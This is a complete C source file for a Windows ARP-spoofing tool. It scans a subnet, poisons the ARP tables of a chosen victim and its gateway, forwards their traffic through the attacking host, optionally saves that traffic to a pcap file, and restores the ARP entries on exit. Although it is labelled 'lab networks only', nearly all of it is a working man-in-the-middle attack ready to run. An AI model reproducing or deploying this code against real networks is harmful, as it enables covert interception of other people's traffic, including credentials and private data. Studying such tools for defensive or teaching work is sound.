/* ============================================================
   arpspoof.c  -  ARP spoof / L2 man-in-the-middle for a lab network only.

   What it does: tells the victim "gateway IP is at my MAC" and tells the
   gateway "victim IP is at my MAC", then forwards every frame that arrives
   at our MAC by rewriting the destination MAC back to the real peer.
   Both sides keep working; their traffic passes through this host and can be
   saved as a pcap (--out).

   Needs: Npcap (installed with Wireshark). wpcap.dll is loaded at runtime,
   no import library, no third-party runtime. Reading/writing adapters uses
   iphlpapi (GetAdaptersAddresses, SendARP). No admin required when Npcap
   allows non-admin capture.

   Build: see build.bat in the parent folder.
   ============================================================ */
#define _WIN32_WINNT 0x0601
#include <winsock2.h>
#include <windows.h>
#include <iphlpapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <time.h>
#include <stdarg.h>

#ifdef ARPSPOOF_AS_LIB     /* included by the GUI build: hide the CLI entry point */
#define main arpspoof_cli_main
#endif

/* ---------- pcap entry points loaded from wpcap.dll ---------- */
typedef void *(*fn_pcap_open_live)(const char *, int, int, int, char *);
typedef int (*fn_pcap_sendpacket)(void *, const unsigned char *, int);
typedef int (*fn_pcap_next_ex)(void *, void **, const unsigned char **);
typedef void (*fn_pcap_close)(void *);
typedef char *(*fn_pcap_geterr)(void *);

static fn_pcap_open_live   p_open_live;
static fn_pcap_sendpacket  p_sendpacket;
static fn_pcap_next_ex     p_next_ex;
static fn_pcap_close       p_close;
static fn_pcap_geterr      p_geterr;

static volatile int g_stop = 0;

static double now_s(void)
{
    return (double)GetTickCount64() / 1000.0;
}
static BOOL WINAPI on_ctrl(DWORD t) { (void)t; g_stop = 1; return TRUE; }

/* ---------- helpers ---------- */
static int parse_ip(const char *s, unsigned long *out)
{
    unsigned a, b, c, d;
    if (sscanf(s, "%u.%u.%u.%u", &a, &b, &c, &d) != 4) return 0;
    if (a > 255 || b > 255 || c > 255 || d > 255) return 0;
    *out = ((unsigned long)a << 24) | ((unsigned long)b << 16) | ((unsigned long)c << 8) | d;
    return 1;
}

static void ip_str(unsigned long ip, char *out, size_t n)
{
    snprintf(out, n, "%lu.%lu.%lu.%lu", (ip >> 24) & 255, (ip >> 16) & 255, (ip >> 8) & 255, ip & 255);
}

static void mac_str(const unsigned char *m, char *out, size_t n)
{
    snprintf(out, n, "%02x:%02x:%02x:%02x:%02x:%02x", m[0], m[1], m[2], m[3], m[4], m[5]);
}

static void wide_to_utf8(const wchar_t *w, char *out, int n)
{
    if (!w || !*w) { out[0] = 0; return; }
    WideCharToMultiByte(CP_UTF8, 0, w, -1, out, n, NULL, NULL);
}

/* ---------- adapter enumeration ---------- */
#define MAX_ADAPTERS 32
typedef struct {
    char  description[256];
    char  pcap_dev[300];
    unsigned long ip;
    unsigned long gateway;
    unsigned char mac[6];
    int   has_mac;
    int   prefix;          /* subnet prefix length, e.g. 20 */
} ADAPTER;

static int list_adapters(ADAPTER *out, int max)
{
    ULONG size = 0;
    GetAdaptersAddresses(AF_INET, GAA_FLAG_INCLUDE_GATEWAYS, NULL, NULL, &size);
    if (size == 0) return 0;
    IP_ADAPTER_ADDRESSES *buf = (IP_ADAPTER_ADDRESSES *)malloc(size);
    if (!buf) return 0;
    if (GetAdaptersAddresses(AF_INET, GAA_FLAG_INCLUDE_GATEWAYS, NULL, buf, &size) != NO_ERROR) {
        free(buf);
        return 0;
    }
    int n = 0;
    for (IP_ADAPTER_ADDRESSES *a = buf; a && n < max; a = a->Next) {
        if (a->IfType == IF_TYPE_SOFTWARE_LOOPBACK) continue;
        if (a->OperStatus != IfOperStatusUp) continue;
        if (!a->FirstUnicastAddress) continue;
        struct sockaddr_in *sa = (struct sockaddr_in *)a->FirstUnicastAddress->Address.lpSockaddr;
        if (!sa || sa->sin_family != AF_INET) continue;
        ADAPTER ad;
        memset(&ad, 0, sizeof(ad));
        wide_to_utf8(a->Description, ad.description, sizeof(ad.description));
        snprintf(ad.pcap_dev, sizeof(ad.pcap_dev), "\\Device\\NPF_%s", a->AdapterName);
        ad.ip = ntohl(sa->sin_addr.S_un.S_addr);
        ad.prefix = (int)a->FirstUnicastAddress->OnLinkPrefixLength;
        if (a->FirstGatewayAddress) {
            struct sockaddr_in *gw = (struct sockaddr_in *)a->FirstGatewayAddress->Address.lpSockaddr;
            if (gw && gw->sin_family == AF_INET) ad.gateway = ntohl(gw->sin_addr.S_un.S_addr);
        }
        if (a->PhysicalAddressLength == 6) {
            memcpy(ad.mac, a->PhysicalAddress, 6);
            ad.has_mac = 1;
        }
        out[n++] = ad;
    }
    free(buf);
    return n;
}

/* ---------- wpcap loading ---------- */
static int load_wpcap(const char *exe_dir)
{
    HMODULE h = NULL;
    char path[512];
    const char *cands[] = {
        "wpcap.dll",
        "C:\\Windows\\System32\\Npcap\\wpcap.dll",
        "C:\\Windows\\System32\\wpcap.dll",
        NULL
    };
    if (exe_dir && *exe_dir) {
        snprintf(path, sizeof(path), "%s\\wpcap.dll", exe_dir);
        h = LoadLibraryA(path);
    }
    for (int i = 0; !h && cands[i]; i++) h = LoadLibraryA(cands[i]);
    if (!h) { fprintf(stderr, "[!] wpcap.dll not found. Install Wireshark / Npcap.\n"); return 0; }
    p_open_live  = (fn_pcap_open_live)GetProcAddress(h, "pcap_open_live");
    p_sendpacket = (fn_pcap_sendpacket)GetProcAddress(h, "pcap_sendpacket");
    p_next_ex    = (fn_pcap_next_ex)GetProcAddress(h, "pcap_next_ex");
    p_close      = (fn_pcap_close)GetProcAddress(h, "pcap_close");
    p_geterr     = (fn_pcap_geterr)GetProcAddress(h, "pcap_geterr");
    if (!p_open_live || !p_sendpacket || !p_next_ex || !p_close) {
        fprintf(stderr, "[!] wpcap.dll loaded but exports are missing.\n");
        return 0;
    }
    return 1;
}

/* ---------- ARP frame ---------- */
static int build_arp(unsigned char *f, const unsigned char *edst, const unsigned char *esrc,
                     unsigned short op, const unsigned char *sha, unsigned long spa,
                     const unsigned char *tha, unsigned long tpa)
{
    memset(f, 0, 60);
    memcpy(f + 0, edst, 6);
    memcpy(f + 6, esrc, 6);
    f[12] = 0x08; f[13] = 0x06;
    f[14] = 0x00; f[15] = 0x01;            /* ethernet */
    f[16] = 0x08; f[17] = 0x00;            /* ipv4 */
    f[18] = 6; f[19] = 4;
    f[20] = (unsigned char)(op >> 8); f[21] = (unsigned char)(op & 0xff);
    memcpy(f + 22, sha, 6);
    f[28] = (spa >> 24) & 255; f[29] = (spa >> 16) & 255; f[30] = (spa >> 8) & 255; f[31] = spa & 255;
    memcpy(f + 32, tha, 6);
    f[38] = (tpa >> 24) & 255; f[39] = (tpa >> 16) & 255; f[40] = (tpa >> 8) & 255; f[41] = tpa & 255;
    return 60;
}

static int send_frame(void *h, const unsigned char *f, int len)
{
    if (p_sendpacket(h, f, len) != 0) {
        if (p_geterr) fprintf(stderr, "[!] send failed: %s\n", p_geterr(h));
        return 0;
    }
    return 1;
}

static void usage(void)
{
    printf("arpspoof - ARP spoof / L2 man-in-the-middle (lab networks only)\n\n");
    printf("  arpspoof --list                         list adapters\n");
    printf("  arpspoof --scan [--iface N]             ARP-scan this subnet, list live hosts\n");
    printf("  arpspoof --iface N --target IP --check  resolve peers, send nothing\n");
    printf("  arpspoof --iface N --target IP [--gateway IP] [--interval S] [--duration S] [--out FILE]\n\n");
    printf("  --iface N      adapter number from --list (default: first with a gateway)\n");
    printf("  --scan         send ARP requests for the whole subnet and list who answers\n");
    printf("  --target IP    victim host\n");
    printf("  --gateway IP   default gateway (default: from the adapter)\n");
    printf("  --interval S   seconds between poison frames (default 1.5)\n");
    printf("  --duration S   stop after S seconds, 0 = until Ctrl+C\n");
    printf("  --out FILE     write forwarded frames to a pcap file\n");
    printf("  --check        only resolve and print; does not change any ARP table\n\n");
    printf("Ctrl+C restores both peers' ARP entries and exits.\n");
}


/* ---------- ARP scan ---------- */
#define SCAN_MAX 512
typedef struct {
    unsigned long ip;
    unsigned char mac[6];
    double rtt_ms;
} HOST;

static HOST g_hosts[SCAN_MAX];
static int  g_nhosts = 0;

static int host_index(unsigned long ip)
{
    for (int i = 0; i < g_nhosts; i++) if (g_hosts[i].ip == ip) return i;
    return -1;
}

static void host_add(unsigned long ip, const unsigned char *mac, double rtt_ms)
{
    if (g_nhosts >= SCAN_MAX) return;
    memcpy(g_hosts[g_nhosts].mac, mac, 6);
    g_hosts[g_nhosts].ip = ip;
    g_hosts[g_nhosts].rtt_ms = rtt_ms;
    g_nhosts++;
}

static const char *mac_vendor(const unsigned char *m)
{
    /* well-known OUI prefixes seen in labs */
    static const unsigned char oui[][3] = {
        {0x00,0x15,0x5d}, {0x00,0x50,0x56}, {0x00,0x0c,0x29}, {0x08,0x00,0x27},
        {0x52,0x54,0x00}, {0x00,0x1a,0x11}
    };
    static const char *names[] = {"Hyper-V", "VMware", "VMware", "VirtualBox", "QEMU", "Google"};
    for (int i = 0; i < 6; i++)
        if (!memcmp(oui[i], m, 3)) return names[i];
    return "";
}

/* returns number of hosts found */
static int arp_scan(void *h, ADAPTER *A, int verbose)
{
    int prefix = A->prefix;
    if (prefix < 8 || prefix > 30) {
        fprintf(stderr, "[!] unexpected subnet prefix /%d, pass --gateway or check the adapter\n", prefix);
        return 0;
    }
    unsigned int mask = prefix == 0 ? 0 : (0xffffffffu << (32 - prefix));
    unsigned long net = A->ip & mask;
    unsigned long bcast = net | (~mask & 0xffffffffu);
    unsigned long first = net + 1, last = bcast - 1;
    unsigned long total = last - first + 1;
    unsigned long cap = total;
    if (cap > 8192) {
        printf("[!] subnet /%d has %lu addresses, scanning the first 8192 only\n", prefix, total);
        cap = 8192;
    }
    char s1[32], s2[32];
    ip_str(first, s1, sizeof(s1));
    ip_str(last, s2, sizeof(s2));
    printf("[*] scanning %s .. %s (%lu addresses) via ARP\n", s1, s2, cap);

    unsigned char req[60];
    unsigned char zero[6] = {0};
    g_nhosts = 0;
    host_add(A->ip, A->mac, 0.0);        /* a host never answers ARP for itself */
    for (int round = 0; round < 2; round++) {
        double t_send = now_s();
        for (unsigned long i = 0; i < cap; i++) {
            unsigned long ip = first + i;
            build_arp(req, (const unsigned char *)"\xff\xff\xff\xff\xff\xff", A->mac, 1,
                      A->mac, A->ip, zero, ip);
            send_frame(h, req, 60);
            if ((i & 63) == 63) Sleep(1);      /* pace a little */
        }
        double t_end = now_s() + (round == 0 ? 1.2 : 0.8);
        (void)t_send;
        while (now_s() < t_end && !g_stop) {
            void *hdr = NULL;
            const unsigned char *data = NULL;
            int rc = p_next_ex(h, &hdr, &data);
            if (rc != 1 || !hdr || !data) continue;
            uint32_t caplen = *(uint32_t *)((unsigned char *)hdr + 8);
            if (caplen < 42 || data[12] != 0x08 || data[13] != 0x06) continue;
            unsigned short op = (unsigned short)((data[20] << 8) | data[21]);
            if (op != 2) continue;
            unsigned long sip = ((unsigned long)data[28] << 24) | ((unsigned long)data[29] << 16) |
                                ((unsigned long)data[30] << 8) | data[31];
            if (sip < first || sip > last) continue;
            if (host_index(sip) >= 0) continue;
            double rtt = (now_s() - t_send) * 1000.0;
            host_add(sip, data + 22, rtt);
        }
    }
    /* sort by IP (simple insertion sort) */
    for (int i = 1; i < g_nhosts; i++) {
        HOST key = g_hosts[i];
        int j = i - 1;
        while (j >= 0 && g_hosts[j].ip > key.ip) { g_hosts[j + 1] = g_hosts[j]; j--; }
        g_hosts[j + 1] = key;
    }
    if (verbose) {
        printf("\n%-16s %-18s %s\n", "IP", "MAC", "note");
        printf("--------------------------------------------------------------\n");
        for (int i = 0; i < g_nhosts; i++) {
            char ip[32], mac[32], note[128] = "";
            ip_str(g_hosts[i].ip, ip, sizeof(ip));
            mac_str(g_hosts[i].mac, mac, sizeof(mac));
            const char *v = mac_vendor(g_hosts[i].mac);
            if (g_hosts[i].ip == A->ip) strcat(note, "this host");
            if (A->gateway && g_hosts[i].ip == A->gateway) {
                if (*note) strcat(note, ", ");
                strcat(note, "gateway");
            }
            if (*v) {
                if (*note) strcat(note, ", ");
                strcat(note, v);
            } else if (g_hosts[i].mac[0] & 0x02) {
                if (*note) strcat(note, ", ");
                strcat(note, "locally-administered");
            }
            printf("%-16s %-18s %s\n", ip, mac, note);
        }
        printf("--------------------------------------------------------------\n");
    }
    printf("[*] %d host(s) listed (self + replies)\n", g_nhosts);
    return g_nhosts;
}

static int write_pcap_header(FILE *f)
{
    unsigned char h[24] = {0};
    h[0] = 0xd4; h[1] = 0xc3; h[2] = 0xb2; h[3] = 0xa1;   /* magic 0xa1b2c3d4 little endian */
    h[4] = 2; h[5] = 0; h[6] = 4; h[7] = 0;               /* version 2.4 */
    h[16] = 0xff; h[17] = 0xff;                           /* snaplen 65535 (offsets 16..19) */
    h[20] = 1;                                            /* linktype ethernet (offsets 20..23) */
    return fwrite(h, 1, 24, f) == 24;
}


/* ---------- shared core (used by both the CLI and the GUI build) ---------- */
typedef void (*ap_log_fn)(void *user, const char *msg);

typedef struct {
    ADAPTER      *A;
    unsigned long target_ip, gateway_ip;
    unsigned char tg_mac[6], gw_mac[6];
    const char   *out_path;
    double        interval, duration;
    volatile int *stop;
    ap_log_fn     log;
    void         *log_user;
    unsigned long poisoned, forwarded;
} MITM;

static void ap_logf(MITM *m, const char *fmt, ...)
{
    char buf[512];
    va_list ap;
    if (!m->log) return;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    m->log(m->log_user, buf);
}

static void ap_exe_dir(char *out, int n)
{
    GetModuleFileNameA(NULL, out, (DWORD)n);
    char *s = strrchr(out, '\\');
    if (s) *s = 0;
}

int ap_open_adapter(ADAPTER *A, void **out_h, char *err, int errlen)
{
    char dir[512];
    ap_exe_dir(dir, sizeof(dir));
    if (!load_wpcap(dir)) { snprintf(err, errlen, "wpcap.dll not found (install Wireshark/Npcap)"); return 1; }
    char eb[256] = {0};
    void *h = p_open_live(A->pcap_dev, 65535, 1, 20, eb);
    if (!h) { snprintf(err, errlen, "%s", eb); return 1; }
    *out_h = h;
    return 0;
}

int ap_resolve_mac(unsigned long ip, unsigned long my_ip, unsigned char *mac)
{
    ULONG len = 6;
    if (SendARP((IPAddr)htonl(ip), (IPAddr)htonl(my_ip), mac, &len) != NO_ERROR || len != 6) return 1;
    return 0;
}

int ap_scan(ADAPTER *A, int *n_hosts, char *err, int errlen)
{
    void *h = NULL;
    if (ap_open_adapter(A, &h, err, errlen)) return 1;
    *n_hosts = arp_scan(h, A, 0);
    p_close(h);
    return 0;
}

int ap_run_mitm(MITM *m)
{
    void *h = NULL;
    char err[256] = {0};
    if (ap_open_adapter(m->A, &h, err, sizeof(err))) { ap_logf(m, "cannot open adapter: %s", err); return 1; }

    FILE *outf = NULL;
    if (m->out_path && *m->out_path) {
        outf = fopen(m->out_path, "wb");
        if (!outf) ap_logf(m, "cannot write %s (continuing without pcap)", m->out_path);
        else write_pcap_header(outf);
    }

    ADAPTER *A = m->A;
    unsigned char frame[2048];
    unsigned char poison_v[60], poison_g[60], restore_v[60], restore_g[60];

    build_arp(frame, m->tg_mac, A->mac, 2, A->mac, m->gateway_ip, m->tg_mac, m->target_ip);
    memcpy(poison_v, frame, 60);
    build_arp(frame, m->gw_mac, A->mac, 2, A->mac, m->target_ip, m->gw_mac, m->gateway_ip);
    memcpy(poison_g, frame, 60);
    build_arp(frame, m->tg_mac, m->gw_mac, 2, m->gw_mac, m->gateway_ip, m->tg_mac, m->target_ip);
    memcpy(restore_v, frame, 60);
    build_arp(frame, m->gw_mac, m->tg_mac, 2, m->tg_mac, m->target_ip, m->gw_mac, m->gateway_ip);
    memcpy(restore_g, frame, 60);

    double t0 = now_s(), last = 0;
    m->poisoned = 0;
    m->forwarded = 0;
    while (!*(m->stop)) {
        double now = now_s();
        if (m->duration > 0 && (now - t0) >= m->duration) break;
        if (now - last >= m->interval) {
            send_frame(h, poison_v, 60);
            send_frame(h, poison_g, 60);
            m->poisoned++;
            last = now;
        }
        void *hdr = NULL;
        const unsigned char *data = NULL;
        int rc = p_next_ex(h, &hdr, &data);
        if (rc == 1 && hdr && data) {
            uint32_t caplen = *(uint32_t *)((unsigned char *)hdr + 8);
            if (caplen >= 14 && caplen <= 2048) {
                if (memcmp(data, A->mac, 6) == 0) {
                    const unsigned char *to = NULL;
                    if (memcmp(data + 6, m->tg_mac, 6) == 0) to = m->gw_mac;
                    else if (memcmp(data + 6, m->gw_mac, 6) == 0) to = m->tg_mac;
                    if (to) {
                        memcpy(frame, data, caplen);
                        memcpy(frame, to, 6);
                        send_frame(h, frame, (int)caplen);
                        m->forwarded++;
                        if (outf) {
                            struct { uint32_t ts_sec, ts_usec, caplen, len; } ph;
                            SYSTEMTIME st;
                            GetSystemTime(&st);
                            ph.ts_sec = (uint32_t)time(NULL);
                            ph.ts_usec = (uint32_t)st.wMilliseconds * 1000;
                            ph.caplen = caplen;
                            ph.len = caplen;
                            fwrite(&ph, 1, 16, outf);
                            fwrite(data, 1, caplen, outf);
                        }
                    }
                }
            }
        }
    }

    ap_logf(m, "restoring ARP for both peers");
    for (int i = 0; i < 5; i++) {
        send_frame(h, restore_v, 60);
        send_frame(h, restore_g, 60);
        Sleep(150);
    }
    if (outf) fclose(outf);
    p_close(h);
    ap_logf(m, "restored: poison %lu, forwarded %lu", m->poisoned, m->forwarded);
    return 0;
}

static void cli_log(void *u, const char *s)
{
    (void)u;
    printf("%s\n", s);
}

int main(int argc, char **argv)
{
    int check = 0, list = 0, iface = 0, scan = 0;
    double interval = 1.5, duration = 0.0;
    const char *target_s = NULL, *gateway_s = NULL, *out_path = NULL;

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--list")) list = 1;
        else if (!strcmp(argv[i], "--check")) check = 1;
        else if (!strcmp(argv[i], "--scan")) scan = 1;
        else if (!strcmp(argv[i], "--iface") && i + 1 < argc) iface = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--target") && i + 1 < argc) target_s = argv[++i];
        else if (!strcmp(argv[i], "--gateway") && i + 1 < argc) gateway_s = argv[++i];
        else if (!strcmp(argv[i], "--interval") && i + 1 < argc) interval = atof(argv[++i]);
        else if (!strcmp(argv[i], "--duration") && i + 1 < argc) duration = atof(argv[++i]);
        else if (!strcmp(argv[i], "--out") && i + 1 < argc) out_path = argv[++i];
        else { usage(); return 1; }
    }

    ADAPTER ads[MAX_ADAPTERS];
    int n = list_adapters(ads, MAX_ADAPTERS);
    if (n == 0) { fprintf(stderr, "[!] no IPv4 adapter found\n"); return 1; }

    if (list) {
        for (int i = 0; i < n; i++) {
            char ip[32], gw[32], mac[32];
            ip_str(ads[i].ip, ip, sizeof(ip));
            ip_str(ads[i].gateway, gw, sizeof(gw));
            mac_str(ads[i].mac, mac, sizeof(mac));
            printf("  #%d  %-28s ip %-15s %s  gw %s\n", i + 1, ads[i].description, ip,
                   ads[i].has_mac ? mac : "mac ?", ads[i].gateway ? gw : "-");
        }
        return 0;
    }

    if (!target_s && !scan) { usage(); return 1; }

    /* pick adapter */
    int pick = -1;
    if (iface >= 1 && iface <= n) pick = iface - 1;
    else {
        for (int i = 0; i < n; i++) if (ads[i].gateway) { pick = i; break; }
        if (pick < 0) pick = 0;
    }
    ADAPTER *A = &ads[pick];
    if (!A->has_mac) { fprintf(stderr, "[!] adapter has no MAC\n"); return 1; }

    if (scan) {
        char exe0[512] = {0}, *sl0;
        GetModuleFileNameA(NULL, exe0, sizeof(exe0));
        if ((sl0 = strrchr(exe0, '\\')) != NULL) *sl0 = 0;
        if (!load_wpcap(exe0)) return 1;
        char eb[256] = {0};
        void *hs = p_open_live(A->pcap_dev, 65535, 1, 20, eb);
        if (!hs) { fprintf(stderr, "[!] cannot open %s: %s\n", A->pcap_dev, eb); return 1; }
        char ipb[32];
        ip_str(A->ip, ipb, sizeof(ipb));
        printf("[*] adapter #%d  %s  ip %s/%d\n", pick + 1, A->description, ipb, A->prefix);
        SetConsoleCtrlHandler(on_ctrl, TRUE);
        arp_scan(hs, A, 1);
        p_close(hs);
        return 0;
    }

    unsigned long target_ip = 0, gateway_ip = 0;
    if (!parse_ip(target_s, &target_ip)) { fprintf(stderr, "[!] bad target IP\n"); return 1; }
    if (gateway_s) {
        if (!parse_ip(gateway_s, &gateway_ip)) { fprintf(stderr, "[!] bad gateway IP\n"); return 1; }
    } else gateway_ip = A->gateway;
    if (!gateway_ip) { fprintf(stderr, "[!] no gateway; pass --gateway\n"); return 1; }

    char tmp[32];
    ip_str(A->ip, tmp, sizeof(tmp));      printf("[*] adapter #%d  %s  ip %s\n", pick + 1, A->description, tmp);
    mac_str(A->mac, tmp, sizeof(tmp));    printf("[*] my mac      %s\n", tmp);
    ip_str(gateway_ip, tmp, sizeof(tmp)); printf("[*] gateway     %s\n", tmp);
    ip_str(target_ip, tmp, sizeof(tmp));  printf("[*] target      %s\n", tmp);

    /* resolve peer MACs (normal ARP, harmless) */
    unsigned char gw_mac[6] = {0}, tg_mac[6] = {0};
    ULONG len = 6;
    if (SendARP((IPAddr)htonl(gateway_ip), (IPAddr)htonl(A->ip), gw_mac, &len) != NO_ERROR || len != 6) {
        fprintf(stderr, "[!] could not resolve gateway MAC (is it reachable?)\n");
        return 1;
    }
    len = 6;
    if (SendARP((IPAddr)htonl(target_ip), (IPAddr)htonl(A->ip), tg_mac, &len) != NO_ERROR || len != 6) {
        fprintf(stderr, "[!] could not resolve target MAC (host offline?)\n");
        return 1;
    }
    mac_str(gw_mac, tmp, sizeof(tmp)); printf("[*] gateway mac %s\n", tmp);
    mac_str(tg_mac, tmp, sizeof(tmp)); printf("[*] target mac  %s\n", tmp);

    if (check) {
        printf("[*] check mode: adapter open test only, no ARP table touched\n");
        return 0;
    }

    SetConsoleCtrlHandler(on_ctrl, TRUE);
    printf("[*] poisoning: victim <-> gateway via this host\n");
    printf("[*] Ctrl+C to stop; ARP will be restored on exit\n");

    MITM m;
    memset(&m, 0, sizeof(m));
    m.A = A;
    m.target_ip = target_ip;
    m.gateway_ip = gateway_ip;
    memcpy(m.tg_mac, tg_mac, 6);
    memcpy(m.gw_mac, gw_mac, 6);
    m.out_path = out_path;
    m.interval = interval;
    m.duration = duration;
    m.stop = &g_stop;
    m.log = cli_log;
    if (ap_run_mitm(&m) != 0) return 1;
    printf("[*] done: poison frames %lu, forwarded frames %lu\n", m.poisoned, m.forwarded);
    return 0;

}
